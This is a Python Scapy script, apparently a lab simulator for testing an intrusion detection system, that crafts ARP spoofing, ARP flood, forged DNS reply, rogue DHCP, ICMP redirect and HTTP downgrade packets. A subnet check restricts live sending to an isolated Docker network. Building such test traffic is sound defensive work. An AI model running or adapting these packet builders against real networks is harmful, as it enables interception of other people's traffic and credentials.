#!/usr/bin/env python3
"""Isolated Docker-lab attack simulator for testing MitM IDPS detection & IPS blocking.

Safety: Live packet injection is strictly restricted to the isolated br-mitm Docker
subnet (10.10.0.0/24). Outside that subnet, only --pcap-out offline generation is allowed.
"""

from __future__ import annotations

import argparse
import ipaddress
import time
from typing import Any

from scapy.all import (
    ARP,
    BOOTP,
    DHCP,
    DNS,
    DNSQR,
    DNSRR,
    Ether,
    ICMP,
    IP,
    Raw,
    TCP,
    UDP,
    get_if_addr,
    sendp,
    wrpcap,
)

LAB_SUBNET = ipaddress.ip_network("10.10.0.0/24")
SCENARIOS = (
    "arp-spoof",
    "arp-storm",
    "dns-spoof",
    "dhcp-rogue",
    "icmp-redirect",
    "http-downgrade",
    "multistage",
)


def _assert_isolated_lab(iface: str) -> None:
    """Abort live injection unless iface has an IPv4 address inside 10.10.0.0/24."""
    try:
        ip_str = str(get_if_addr(iface) or "").strip()
        ip_obj = ipaddress.ip_address(ip_str)
    except Exception as exc:
        raise SystemExit(
            f"[SAFETY ABORT] Cannot verify IPv4 address for interface {iface!r}: {exc}. "
            "Run inside container `mitm_attacker` (10.10.0.0/24) or use --pcap-out."
        ) from exc

    if ip_obj not in LAB_SUBNET:
        raise SystemExit(
            f"[SAFETY ABORT] Interface {iface!r} IP {ip_str} is NOT inside isolated lab "
            f"subnet {LAB_SUBNET}. Refusing live packet injection."
        )


def _build_arp_spoof(args: argparse.Namespace) -> list[Any]:
    pkt = (
        Ether(src=args.attacker_mac, dst="ff:ff:ff:ff:ff:ff")
        / ARP(
            op=2,
            hwsrc=args.attacker_mac,
            psrc=args.victim_ip,
            hwdst=args.gateway_mac,
            pdst=args.gateway_ip,
        )
    )
    return [pkt for _ in range(max(1, args.count))]


def _build_arp_storm(args: argparse.Namespace) -> list[Any]:
    pkts: list[Any] = []
    storm_count = max(25, args.count)
    for idx in range(storm_count):
        target_host = 100 + (idx % 120)
        pkts.append(
            Ether(src=args.attacker_mac, dst="ff:ff:ff:ff:ff:ff")
            / ARP(
                op=1,
                hwsrc=args.attacker_mac,
                psrc=args.attacker_ip,
                pdst=f"10.10.0.{target_host}",
            )
        )
    return pkts


def _build_dns_spoof(args: argparse.Namespace) -> list[Any]:
    pkt = (
        Ether(src=args.attacker_mac, dst=args.gateway_mac)
        / IP(src=args.attacker_ip, dst=args.victim_ip)
        / UDP(sport=53, dport=53000)
        / DNS(
            id=0xBEEF,
            qr=1,
            aa=1,
            qd=DNSQR(qname=args.domain),
            an=DNSRR(rrname=args.domain, type="A", ttl=60, rdata=args.attacker_ip),
        )
    )
    return [pkt for _ in range(max(1, args.count))]


def _build_dhcp_rogue(args: argparse.Namespace) -> list[Any]:
    pkt = (
        Ether(src=args.attacker_mac, dst="ff:ff:ff:ff:ff:ff")
        / IP(src=args.attacker_ip, dst="255.255.255.255")
        / UDP(sport=67, dport=68)
        / BOOTP(op=2, yiaddr="10.10.0.150", siaddr=args.attacker_ip)
        / DHCP(
            options=[
                ("message-type", "offer"),
                ("server_id", args.attacker_ip),
                ("subnet_mask", "255.255.255.0"),
                ("router", args.attacker_ip),
                "end",
            ]
        )
    )
    return [pkt for _ in range(max(1, args.count))]


def _build_icmp_redirect(args: argparse.Namespace) -> list[Any]:
    pkt = (
        Ether(src=args.attacker_mac, dst=args.gateway_mac)
        / IP(src=args.attacker_ip, dst=args.victim_ip)
        / ICMP(type=5, code=1, gw=args.attacker_ip)
        / IP(src=args.victim_ip, dst="8.8.8.8")
    )
    return [pkt for _ in range(max(1, args.count))]


def _build_http_downgrade(args: argparse.Namespace) -> list[Any]:
    payload = (
        f"GET /login HTTP/1.1\r\n"
        f"Host: {args.domain}\r\n"
        f"User-Agent: mitm-lab-simulator\r\n\r\n"
    ).encode("utf-8")
    pkt = (
        Ether(src=args.attacker_mac, dst=args.gateway_mac)
        / IP(src=args.victim_ip, dst=args.attacker_ip)
        / TCP(sport=44123, dport=80, flags="PA")
        / Raw(load=payload)
    )
    return [pkt for _ in range(max(1, args.count))]


def build_packets(args: argparse.Namespace) -> list[Any]:
    """Build Scapy packet list for the chosen attack simulation scenario."""
    builders = {
        "arp-spoof": _build_arp_spoof,
        "arp-storm": _build_arp_storm,
        "dns-spoof": _build_dns_spoof,
        "dhcp-rogue": _build_dhcp_rogue,
        "icmp-redirect": _build_icmp_redirect,
        "http-downgrade": _build_http_downgrade,
    }
    if args.scenario == "multistage":
        return (
            _build_arp_spoof(args)[:1]
            + _build_dns_spoof(args)[:1]
            + _build_http_downgrade(args)[:1]
        )
    return builders[args.scenario](args)


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Isolated br-mitm Docker lab attacker simulator for MitM IDPS"
    )
    parser.add_argument(
        "--scenario",
        required=True,
        choices=SCENARIOS,
        help="Attack scenario to simulate",
    )
    parser.add_argument("--iface", default="eth0", help="Lab interface (default: eth0)")
    parser.add_argument(
        "--attacker-mac",
        default="02:42:0a:0a:00:20",
        help="Attacker MAC inside br-mitm (default: 02:42:0a:0a:00:20)",
    )
    parser.add_argument(
        "--attacker-ip",
        default="10.10.0.20",
        help="Attacker IP inside br-mitm (default: 10.10.0.20)",
    )
    parser.add_argument(
        "--victim-ip",
        default="10.10.0.10",
        help="Victim IP inside br-mitm (default: 10.10.0.10)",
    )
    parser.add_argument(
        "--gateway-ip",
        default="10.10.0.30",
        help="IDPS gateway IP inside br-mitm (default: 10.10.0.30)",
    )
    parser.add_argument(
        "--gateway-mac",
        default="02:42:0a:0a:00:30",
        help="IDPS gateway MAC inside br-mitm (default: 02:42:0a:0a:00:30)",
    )
    parser.add_argument(
        "--domain",
        default="lab.internal",
        help="Target protected domain (default: lab.internal)",
    )
    parser.add_argument(
        "--count",
        type=int,
        default=3,
        help="Number of packets to send (default: 3; arp-storm forces >= 25)",
    )
    parser.add_argument(
        "--interval",
        type=float,
        default=0.2,
        help="Delay in seconds between packets (default: 0.2; arp-storm uses <= 0.01)",
    )
    parser.add_argument(
        "--pcap-out",
        default="",
        help="Optional output .pcap path to export packets offline without sending live",
    )
    return parser.parse_args(argv)


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    packets = build_packets(args)

    if args.pcap_out:
        wrpcap(args.pcap_out, packets)
        print(
            f"[OK] Wrote {len(packets)} packet(s) for scenario '{args.scenario}' "
            f"to {args.pcap_out}"
        )
        return 0

    _assert_isolated_lab(args.iface)

    if args.scenario == "arp-storm":
        delay = min(0.01, max(0.0, float(args.interval)))
        sendp(packets, iface=args.iface, inter=delay, verbose=False)
    elif args.scenario == "multistage":
        for idx, pkt in enumerate(packets):
            sendp(pkt, iface=args.iface, verbose=False)
            if idx + 1 < len(packets):
                time.sleep(0.5)
    else:
        sendp(packets, iface=args.iface, inter=max(0.0, float(args.interval)), verbose=False)

    print(
        f"[OK] Sent {len(packets)} packet(s) on {args.iface} for scenario '{args.scenario}' "
        f"(MAC={args.attacker_mac})"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
